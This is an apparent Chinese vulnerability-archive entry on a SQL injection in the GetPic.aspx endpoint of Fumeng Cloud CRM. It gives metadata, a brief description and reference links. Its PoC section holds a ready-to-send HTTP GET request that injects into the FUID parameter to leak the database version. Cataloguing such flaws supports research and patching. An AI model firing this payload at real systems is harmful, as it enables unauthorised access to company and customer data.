---
title: 孚盟云CRM GetPic SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云
published: '2025-07-16'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9652.html
biupoc_url: https://poc.biu.life/ti/beJV1SSUinwhJhVnNKp8HeYqhCuVS5g8luyuXyndPT1O2x_9V5Ub4WHJczE7XBcv7FhzFj16edY3c75wZgo
references:
- https://mrxn.net/jswz/fumacrm-GetPic-FUID-sqli.html
- https://ddpoc.com/DVB-2025-9652.html
- https://www.wlaqsys.com/archives/12021
- https://nosec.org/m/share/5899.html
- https://mrxn.net/jswz/fumacrm-geticon-fuid-sqli.html
- https://cn-sec.com/archives/4391740.html
- https://mrxn.net/jswz/fumacrm-GetImage-MouldID-sqli.html
---

# 孚盟云CRM GetPic SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/beJV1SSUinwhJhVnNKp8HeYqhCuVS5g8luyuXyndPT1O2x_9V5Ub4WHJczE7XBcv7FhzFj16edY3c75wZgo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云
- **收录日期**：2025-07-16
- **PoC 状态**：Public

## 描述

上海孚盟软件有限公司孚盟云存在SQL注入漏洞。攻击者可利用漏洞获取数据库敏感信息。

## PoC

```http
GET /Common/GetPic.aspx?FUID=-1'and+1=@@VERSION-- HTTP/1.1
```

独立文件：[`pocs/2025/2025_孚盟云crm-getpic-sql注入漏洞.http`](../../pocs/2025/2025_孚盟云crm-getpic-sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9652.html
- https://mrxn.net/jswz/fumacrm-GetPic-FUID-sqli.html
- https://ddpoc.com/DVB-2025-9652.html
- https://www.wlaqsys.com/archives/12021
- https://nosec.org/m/share/5899.html
- https://mrxn.net/jswz/fumacrm-geticon-fuid-sqli.html
- https://cn-sec.com/archives/4391740.html
- https://mrxn.net/jswz/fumacrm-GetImage-MouldID-sqli.html
